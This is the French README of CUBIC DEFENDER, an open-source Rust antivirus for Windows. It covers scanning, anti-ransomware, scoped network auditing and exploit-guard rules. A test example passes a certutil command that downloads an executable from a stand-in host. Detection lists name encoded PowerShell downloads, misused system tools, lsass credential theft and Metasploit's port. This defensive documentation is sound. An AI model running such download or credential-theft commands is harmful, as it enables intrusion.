# CUBIC DEFENDER

Antivirus open source pour Windows, écrit en Rust. Licence Apache 2.0.

Créé par **METSIEM Éric Gabriel**. © 2026 METSIEM Éric Gabriel.

> **État : MVP en cours.** Scanner en ligne de commande basé sur
> [YARA-X](https://virustotal.github.io/yara-x/) + service Windows de protection en
> temps réel (analyse des nouveaux fichiers, sans pilote noyau pour l'instant).
> Les exécutables ne sont pas signés : testez-les dans une machine virtuelle.

## Installation

Téléchargez `CubicDefender-Setup-x.y.z.exe` depuis la page des releases et lancez-le.
Il installe le logiciel dans `Program Files`, ajoute un raccourci au menu Démarrer
et active la protection en temps réel. La désinstallation (Paramètres > Applications)
retire aussi le service.

## Règles de détection et mises à jour

- Règles de base intégrées : EICAR + 1 240 règles
  [ReversingLabs](https://github.com/reversinglabs/reversinglabs-yara-rules) (licence MIT).
- Le service cherche de nouvelles règles toutes les 6 heures. Les paquets sont
  **signés (Ed25519)** : un paquet modifié ou non signé est refusé.
- Mise à jour manuelle : `cubic-defender update` (administrateur) ou le lien
  « Mettre à jour » dans l'interface. `cubic-defender info` affiche la version des règles.

## Utilisation

```
cubic-defender scan C:\Users\moi\Downloads          analyse un dossier
cubic-defender scan --quarantine C:\chemin          analyse + mise en quarantaine
cubic-defender scan --rules C:\mes-regles C:\chemin  ajoute vos règles .yar
cubic-defender scan --json C:\chemin                 sortie JSON
cubic-defender quarantine list                       liste la quarantaine
cubic-defender quarantine restore <id>               restaure un fichier
cubic-defender quarantine delete <id>                supprime définitivement
```

Codes de sortie : `0` rien trouvé, `1` menace détectée, `2` erreur.

La quarantaine est dans `%ProgramData%\CubicDefender\Quarantine`
(il faut lancer la console en administrateur, ou passer `--quarantine-dir`).

## Interface graphique

Lancez `cubic-defender-ui.exe` (les trois `.exe` doivent rester dans le même dossier).
Elle permet d'activer ou désactiver la protection, de lancer une analyse rapide ou
d'un dossier, de gérer la quarantaine et de consulter le journal. Les actions
sensibles (service, restauration) demandent l'autorisation administrateur.
L'interface utilise WebView2, déjà présent sur Windows 10 et 11.

Au premier lancement, un **assistant** active la protection, ajoute le réseau local au
périmètre et règle les notifications. L'interface reste ensuite active **près de
l'horloge** (clic droit : ouvrir, analyse rapide, quitter) et se lance avec Windows
(désactivable dans **Réglages**). Elle affiche des **notifications Windows** : menace mise
en quarantaine, rançongiciel bloqué, nouvel appareil sur le réseau, fuite de données
possible, tentative d'arrêt de la protection.

### Autoprotection (sans pilote noyau)

- Le processus du service refuse l'arrêt et l'injection à tout programme non SYSTEM.
- `%ProgramData%\CubicDefender` (configuration, signatures, journal) n'est modifiable que
  par SYSTEM et les administrateurs ; les utilisateurs peuvent seulement déposer un
  fichier dans la quarantaine.
- Le service est toujours exécuté depuis `%ProgramFiles%\CUBIC DEFENDER` : la version
  portable y copie son programme de service, pour qu'aucun service SYSTEM ne tourne
  depuis un dossier modifiable par un utilisateur.
- S'il est tué, Windows le relance (2 s, 5 s, 30 s) et il note l'incident dans le journal ;
  l'interface affiche une alerte.

### Mise à jour de l'application

**Réglages › Mise à jour de l'application** vérifie `app-latest.json` sur le dépôt de
mises à jour. Ce fichier est signé avec la même clé Ed25519 que les signatures de virus
et donne l'empreinte SHA-256 de chaque programme. L'interface télécharge, vérifie, puis
`cubic-defender-service app-update` (en administrateur) revérifie la signature et les
empreintes, arrête la protection, remplace les programmes et la relance. Publication :
`cubic-rules-tool app-manifest <version> <dossier des exe> <dépôt de mises à jour> "nouveauté" …`
(variable `RULES_SIGNING_KEY`).

## Anti-rançongiciel (analyse comportementale)

Le service repère un programme qui se comporte comme un rançongiciel, même
inconnu des règles : beaucoup de fichiers modifiés en peu de temps, contenu
devenu chiffré, renommages en `.locked` & co, notes de rançon, et **fichiers-pièges**
cachés (`!cubic-canary.docx`, `~cubic-canary.pdf`) dans les dossiers surveillés.
Le processus responsable est identifié grâce à ETW (journal d'événements du
noyau Windows), arrêté, et son exécutable est mis en quarantaine. Les processus
de Windows et l'Explorateur ne sont jamais arrêtés (alerte seulement).

Réglages dans `config.json` : `behavior`, `canaries`, `kill_ransomware` (tous `true`
par défaut). Un faux rançongiciel inoffensif (`crates/cubic-testtools`, jamais livré)
sert à tester cette protection dans la CI.

## Analyse réseau

L'écran **Réseau** de l'interface (et `cubic-defender net …` en ligne de commande) agit uniquement sur le **périmètre autorisé** : les réseaux et adresses que vous déclarez avoir le droit d'analyser (votre réseau, un client sous mandat, un laboratoire). Toute action, y compris un refus, est inscrite dans un journal d'audit (date, utilisateur Windows, cible, résultat). Une action vise au maximum 4096 adresses ; il n'y a pas de scan « au hasard » d'Internet.

- **Découverte** : ping de chaque adresse puis lecture de la table ARP de Windows (les appareils qui ne répondent pas au ping apparaissent quand même), avec adresse MAC, nom et temps de réponse. Carte du réseau autour de la passerelle.
- **Scan de ports TCP** (connexion complète, sans droits administrateur), avec **identification des services et versions** par nos propres sondes : HTTP (serveur, titre de page), TLS (version, certificat, expiration, auto-signé), SSH, FTP, SMTP, POP3, IMAP, VNC, Telnet, SMB (version, signature exigée ou non), bureau à distance (NLA), MySQL/MariaDB, PostgreSQL, Redis. Faiblesses constatées et ports sensibles signalés.
- **Scan UDP** des ports courants (`--udp top`) : DNS (version), NTP, NetBIOS (nom du poste), SNMP, UPnP, SIP, TFTP, SQL Server Browser, mDNS, Memcached. États : ouvert, fermé, ou « ouvert ou filtré » (pas de réponse).
- **Système probable** (Windows, Linux, iPhone, imprimante, caméra, équipement réseau…) d'après le TTL du ping et les services vus, avec un niveau de confiance. Pas de paquets forgés : pas besoin de Npcap ni des droits administrateur.
- **Connexions actives** : quel programme parle à quelle adresse, filtre « vers Internet ».
- **Capture de paquets** avec **pktmon**, intégré à Windows 10 (2004+) : rien à installer, droits administrateur demandés. Seul le trafic des adresses du périmètre est capturé (un filtre pktmon par entrée, 32 au maximum). Le fichier `.pcapng` est conservé (ouvrable avec Wireshark) et analysé : protocoles, machines qui échangent le plus, conversations, noms DNS demandés, sites HTTPS contactés (nom annoncé en clair dans la connexion), sites HTTP en clair, et alertes (balayage de ports, usurpation ARP, identifiants envoyés en clair, sessions Telnet). Les mots de passe repérés ne sont jamais recopiés dans le rapport.

```
cubic-defender net scope add-local                 # ajoute votre réseau local
cubic-defender net scope add 10.0.0.0/24 --label "Client X, mandat du 12/01"
cubic-defender net discover 192.168.1.0/24
cubic-defender net scan 192.168.1.1 --ports top    # ou all, 1-1024, 22,80,443
cubic-defender net scan 192.168.1.1 --udp top      # ajoute les ports UDP courants
cubic-defender net connections --internet
cubic-defender net capture --seconds 60          # administrateur ; trafic du périmètre
cubic-defender net analyze capture.pcapng        # analyse d'un fichier existant
cubic-defender net audit
```

Périmètre et journal : `%LOCALAPPDATA%\CubicDefender\net-scope.json` et `net-audit.jsonl`. Une cible hors périmètre est refusée (code de sortie 3).

### Profils, vérifications de sécurité, historique, appareils, traceroute, rapport (0.13)

- **Profils de scan** : `rapide` (ports courants, sans identification), `standard` (ports courants, versions, vérifications), `complet` (65 535 ports TCP + UDP courants), `discret` (4 connexions à la fois, pauses entre les essais : moins visible et sans risque pour un petit équipement). Dans l'interface : cartes à choisir au-dessus des résultats, plus « Personnalisé ».
- **Vérifications de sécurité** sur les services trouvés, à la manière des scripts sûrs de Nmap mais écrites par nous et **non intrusives** (aucune exploitation, aucun essai de mot de passe) : SMBv1, signature SMB, RDP sans NLA, Telnet, FTP anonyme, SSH (version 1, algorithmes faibles), VNC sans mot de passe, Redis / Docker / Elasticsearch ouverts, certificats expirés, bientôt expirés ou auto-signés, anciennes versions de TLS, serveur web (version affichée, liste de dossiers, page par défaut, en-têtes de sécurité, méthode TRACE, `/.git`, `/.env`, `server-status`, phpMyAdmin, Tomcat Manager), SNMP, UPnP, TFTP, amplification UDP. Chaque constat a une gravité (critique, élevée, moyenne, faible, info) et **une correction**. Note globale de A à E.
- **Historique et comparaison** : chaque découverte et chaque scan est gardé (300 au plus, `%LOCALAPPDATA%\CubicDefender\net-history`). Le résultat indique ce qui a changé depuis le scan précédent de la même cible : appareils apparus ou disparus, ports ouverts ou fermés, versions modifiées.
- **Appareils connus et alerte « nouvel appareil »** : la première découverte sert de référence ; ensuite, un appareil jamais vu (par son adresse MAC) déclenche une alerte. L'interface surveille la table ARP de Windows toutes les 30 s, **sans envoyer de paquet**. Chaque appareil peut être nommé et marqué « fiable » (`devices.json`).
- **Traceroute** (IPv4) vers une adresse du périmètre : routeurs traversés, temps de réponse, pays et opérateur des routeurs publics (base locale).
- **Rapport d'audit** HTML autonome et imprimable en PDF (Ctrl+P) : note, constats et corrections, CVE des logiciels identifiés, évolution, détail par machine.

```
cubic-defender net profiles
cubic-defender net scan 192.168.1.0/24 --profile standard
cubic-defender net scan 192.168.1.10 --profile complet --vulns
cubic-defender net history
cubic-defender net report --vulns                    # rapport du dernier scan
cubic-defender net traceroute 192.168.1.1
cubic-defender net devices                           # appareils connus, nouveaux signalés
cubic-defender net devices --trust 62:4f:a1:0c:3b:9e --label "Téléphone de Paul"
```

## Carte des menaces (OSINT)

La vue **Carte** montre sur une carte du monde où se trouvent les machines avec lesquelles cet ordinateur communique (connexions actives et, au choix, la dernière capture de paquets), avec des liaisons depuis votre pays. Chaque adresse est comparée à des listes publiques d'adresses malveillantes : une correspondance déclenche une alerte qui nomme le programme responsable. L'onglet Réseau › Connexions affiche aussi le pays et l'opérateur de chaque adresse.

Tout est **local et passif** : aucune adresse n'est envoyée à un service en ligne, et il n'y a aucun scan d'Internet.

- **Pays** : base DB-IP « IP to Country Lite » intégrée au programme (hors ligne).
- **Opérateur** (AS) : tables de routage BGP publiques, téléchargées à la demande (~40 Mo).
- **Listes de blocage** : abuse.ch Feodo Tracker (serveurs de commande de botnets), mise à jour automatique une fois par jour (quelques Ko), plus vos **listes personnelles** : fichiers `.txt` (une IP ou un réseau CIDR par ligne) dans `%LOCALAPPDATA%\CubicDefender\osint\listes-personnelles`.

```
cubic-defender osint status
cubic-defender osint update                     # --lists-only : seulement les listes
cubic-defender osint lookup 8.8.8.8 41.202.219.1
cubic-defender osint map                        # --latest-capture, --capture f.pcapng, --json
cubic-defender osint home CM                    # pays « chez moi » (sinon réglage de Windows)
```

Sources et licences : `crates/cubic-osint/data/SOURCES.txt`. Géolocalisation IP par DB-IP (https://db-ip.com), CC BY 4.0 ; fond de carte Natural Earth (domaine public).

### Vulnérabilités connues (CVE)

```
cubic-defender osint vulns openssh 8.2p1          # CVE d'une version d'un logiciel
cubic-defender net scan 192.168.1.10 --vulns      # scan puis CVE des logiciels repérés
```

Seul le nom du logiciel est envoyé à la base publique NVD (jamais l'adresse scannée) ; la
comparaison des versions se fait sur l'ordinateur, et le résultat est gardé 7 jours. Les CVE
exploitées activement sont signalées grâce au catalogue KEV de la CISA (CC0), téléchargé par
`osint update`. Ce produit utilise l'API NVD mais n'est ni approuvé ni certifié par le NVD.

Pendant une capture de paquets, l'interface affiche en direct les paquets, le débit, les sites
contactés et les protocoles (session ETW du fournisseur Microsoft-Windows-PktMon).

### Analyses rapide, complète, personnalisée et automatiques

```
cubic-defender scan --quick                 # dossiers sensibles, démarrage automatique, programmes lancés
cubic-defender scan --full                  # tous les disques fixes
cubic-defender scan D:\Projets E:\ --exclude D:\Projets\cache --threads 4
cubic-defender scan --quick --list-targets  # affiche seulement les cibles
cubic-defender-service configure --schedule quick --frequency weekly --day 3 --time 12:30 --usb on
```

L'analyse se fait sur plusieurs cœurs (la moitié par défaut). Le service lance l'analyse
planifiée (avec rattrapage si l'ordinateur était éteint) et analyse chaque clé USB ou disque
branché ; les résultats apparaissent dans la vue Analyse de l'interface.

## Confidentialité et fuites de données

```
cubic-defender privacy usage                 # octets envoyés / reçus par programme (relevés par le service)
cubic-defender privacy startup               # programmes au démarrage, avec leur signature
cubic-defender privacy startup-disable "run|user|Run|Nom"   # comme le Gestionnaire des tâches
cubic-defender privacy camera                # dernières utilisations de la caméra et du micro
cubic-defender privacy unsigned              # programmes en cours sans signature valide
cubic-defender privacy signature fichier.exe
cubic-defender firewall block C:\chemin\programme.exe     # administrateur ; unblock, list
cubic-defender-service configure --new-apps on --exfil-mb 50
```

Le service écoute le fournisseur ETW Microsoft-Windows-Kernel-Network : pour chaque
envoi ou réception, Windows donne le processus, la taille et l'adresse distante (jamais
le contenu). Le résumé est écrit toutes les 10 s dans `%ProgramData%\CubicDefender\net-usage.json`.
Deux alertes vont dans le journal : premier accès à Internet d'un programme
(`new_program_online`, après 10 minutes d'apprentissage à la première mise en route) et
fuite probable (`exfiltration_suspected` : plus de 50 Mo envoyés en 10 minutes, et au
moins 3 fois plus que reçu). La vue « Confidentialité » de l'interface montre tout cela
en direct.

## Intelligence réseau (0.15)

L'interface observe toutes les 5 secondes les connexions de l'ordinateur et relit le cache DNS de
Windows toutes les 30 secondes (sans droits administrateur, sans capture de paquets). Pendant la
première heure, CUBIC DEFENDER **apprend le comportement normal** de chaque programme (pays,
ports, écoutes) ; ensuite il signale les écarts. Les menaces évidentes sont signalées dès le début :

- adresse présente dans une liste de blocage (centres de commande de botnets) ;
- port réputé dangereux (Metasploit 4444, IRC de botnets, Tor, minage, SMB ou Telnet vers Internet…) ;
- **balise** : connexions répétées vers le même serveur à intervalle régulier ;
- **balayage** : un programme contacte 20 machines du réseau local (ou 15 adresses sur un même port) en une minute ;
- programme non signé lancé depuis Téléchargements, Temp, AppData\Roaming… qui va sur Internet ;
- DNS : noms générés par algorithme (DGA), tunnel DNS, DNS dynamique ;
- après l'apprentissage : nouveau pays, nouveau port, nouvelle écoute d'un programme connu.

Chaque anomalie est **expliquée en français simple** (ce qui se passe, pourquoi c'est suspect,
explications sans danger possibles, que faire) et reliée à la technique MITRE ATT&CK
correspondante. La **riposte** est toujours simulée d'abord (effets, commandes exactes du pare-feu,
comment annuler) puis appliquée avec l'accord de l'utilisateur (UAC) : bloquer un programme, bloquer
une adresse, couper Internet en gardant le réseau local, ou isoler complètement l'ordinateur. Chaque
riposte est inscrite au journal d'audit réseau.

```
cubic-defender intel watch --secs 120          # observe 2 minutes et affiche les anomalies
cubic-defender intel status                    # niveau de menace, anomalies à examiner
cubic-defender intel explain <id>              # explication complète
cubic-defender intel set <id> allow            # « c'est normal » : ne plus signaler
cubic-defender intel dns                       # noms du cache DNS et leurs indices
cubic-defender intel respond isolate internet  # SIMULATION (rien n'est modifié)
cubic-defender intel respond block-ip 203.0.113.7 --apply   # exécute (administrateur)
cubic-defender intel respond release --apply   # fin de l'isolement
cubic-defender intel active                    # ripostes en place
```

État appris : `%LOCALAPPDATA%\CubicDefender\intel\intel-state.json`. Rien n'est envoyé en ligne.

## Protection avancée (0.16)

Ce qui arrête les attaques encore inconnues des règles. Vue « Protection avancée » de l'interface, commande `cubic-defender protect ...`. Tout fonctionne sans pilote noyau : la réaction a lieu une à deux secondes après l'action (voir « Limites »).

- **Coffre de documents et récupération après rançongiciel** (`cubic-monitor/src/vault.rs`) : le service garde une copie de chaque version saine des documents de Documents, Bureau, Images, Musique et Vidéos (5 versions par fichier, 50 Mo par fichier, 5 Go au total par défaut ; un même contenu n'est stocké qu'une fois). Le dossier `%ProgramData%\CubicDefender\Vault` n'est accessible qu'à SYSTEM et aux administrateurs. Une version au contenu chiffré (en-tête incohérent, texte aléatoire) n'est jamais sauvegardée. Quand un rançongiciel est arrêté, les fichiers qu'il a chiffrés, renommés ou supprimés sont remis dans leur version d'avant l'attaque ; les copies chiffrées et notes de rançon sont mises de côté dans `Vault\remnants`.
- **Garde anti-exploit** (`cubic-behavior/src/exploit.rs`, `cubic-service/src/exploitguard.rs`) : chaque lancement de programme (ETW Microsoft-Windows-Kernel-Process + ligne de commande) est comparé à des règles inspirées de MITRE ATT&CK : document Office/PDF qui lance un interpréteur (T1204.002), suppression des sauvegardes de Windows (T1490), PowerShell caché ou encodé qui télécharge du code (T1059.001, T1027), outils Windows détournés (certutil, mshta, regsvr32, rundll32, bitsadmin, msiexec : T1218), désactivation de Defender/AMSI (T1562.001), faux programme Windows (T1036.005), vol des mots de passe dans lsass (T1003.001), tâche planifiée vers Temp (T1053.005). Gravité critique : arrêt du processus (et du programme parent quand c'est lui qui supprime les sauvegardes, avec quarantaine). Gravité haute : arrêt en option.
- **Score de risque des programmes inconnus** (`cubic-engine/src/risk.rs`) : modèle additif explicable (pas un modèle entraîné), calculé avec le module PE de YARA-X : packer ou code chiffré, section modifiable et exécutable, imports cachés, injection dans d'autres processus, espionnage du clavier, chiffrement + parcours de dossiers, téléchargement, anti-débogage, nom trompeur (`facture.pdf.exe`, caractère U+202E), absence de signature ; une signature valide retire 30 points. Alerte à partir de 60/100 pour chaque nouvel exécutable des dossiers surveillés ; quarantaine automatique possible (désactivée par défaut).

```
cubic-defender protect analyze C:\Users\moi\Downloads\setup.exe
cubic-defender protect check-launch --image C:\Windows\System32\certutil.exe --cmd "certutil -urlcache -f http://x/a.exe a.exe"
cubic-defender protect vault-status
cubic-defender protect vault-list --filter rapport
cubic-defender protect vault-restore "C:\Users\moi\Documents\rapport.docx" --version 2 --to C:\temp\rapport.docx   (administrateur)
cubic-defender protect vault-rollback C:\Users\moi\Documents --before 1765360000                                    (administrateur)
cubic-defender-service configure --exploit-block haute --risk-alert 45 --vault-gb 10                                  (administrateur)
```

Limites (sans pilote noyau) : la garde anti-exploit voit le lancement environ une seconde après lui ; le coffre protège la dernière version enregistrée avant l'attaque, pas une modification faite dans les secondes qui précèdent ; un programme lancé en administrateur peut toujours s'attaquer au coffre. Un pilote minifiltre (V1) supprimerait ces limites mais exige un certificat de signature EV et la signature de Microsoft.

## Protection en temps réel (service)

Dans une console **administrateur** :

```
cubic-defender-service install      installe le service (démarrage automatique)
cubic-defender-service start        active la protection
cubic-defender-service status       état du service
cubic-defender-service stop         arrête la protection
cubic-defender-service uninstall    désinstalle
cubic-defender-service console      même chose, mais dans la fenêtre (pour tester)
```

Par défaut, il surveille Téléchargements, Bureau, Documents et Temp de chaque
utilisateur. Tout nouveau fichier y est analysé et mis en quarantaine s'il est
détecté. Fichiers dans `%ProgramData%\CubicDefender` :

| Fichier | Rôle |
|---|---|
| `config.json` | dossiers surveillés, quarantaine auto, taille max... |
| `events.jsonl` | journal des détections (une ligne JSON par événement) |
| `net-usage.json` | trafic par programme (envoyé, reçu, destinations) |
| `Quarantine\` | fichiers isolés (gérés avec `cubic-defender quarantine ...`) |

Limite connue : sans pilote noyau, l'analyse a lieu juste *après* l'écriture du
fichier. Le pilote prévu en V1 bloquera le fichier *avant* qu'il puisse s'exécuter.

## Tester avec EICAR

Le fichier [EICAR](https://www.eicar.org/download-anti-malware-testfile/) est un faux
virus inoffensif, reconnu par tous les antivirus. Dans une VM, téléchargez `eicar.com`
(Windows Defender peut le supprimer : désactivez la protection en temps réel de la VM
ou ajoutez une exclusion), puis :

```
cubic-defender scan -v C:\dossier-de-test
```

## Organisation du code

| Dossier | Rôle |
|---|---|
| `crates/cubic-engine` | Moteur : compilation des règles YARA-X, analyse, quarantaine |
| `crates/cubic-engine/rules` | Règles intégrées à l'exécutable |
| `crates/cubic-cli` | Exécutable `cubic-defender.exe` (scanner à la demande) |
| `crates/cubic-monitor` | Surveillance des dossiers en temps réel + configuration |
| `crates/cubic-service` | Exécutable `cubic-defender-service.exe` (service Windows) |
| `crates/cubic-net` | Analyse réseau : périmètre, audit, découverte, scan de ports, vérifications de sécurité, historique, appareils connus, traceroute, rapport, capture |
| `crates/cubic-osint` | OSINT : pays et opérateur des IP, listes de blocage, carte des menaces |
| `crates/cubic-privacy` | Confidentialité : trafic par programme, démarrage, caméra et micro, signatures, pare-feu |
| `crates/cubic-intel` | Intelligence réseau : comportement appris, anomalies expliquées, riposte simulée puis appliquée |
| `crates/cubic-ui` | Exécutable `cubic-defender-ui.exe` (interface Tauri, pages dans `ui/`) |
| `tools/logo.svg` | Logo (monogramme « C ») ; `node tools/render_logo.js` puis `python3 tools/make_ico.py` régénèrent les icônes |
| `.github/workflows` | Compilation et tests automatiques sous Windows |

## Compiler

```
cargo test
cargo build --release
```

L'exécutable se trouve dans `target/release/cubic-defender.exe`.
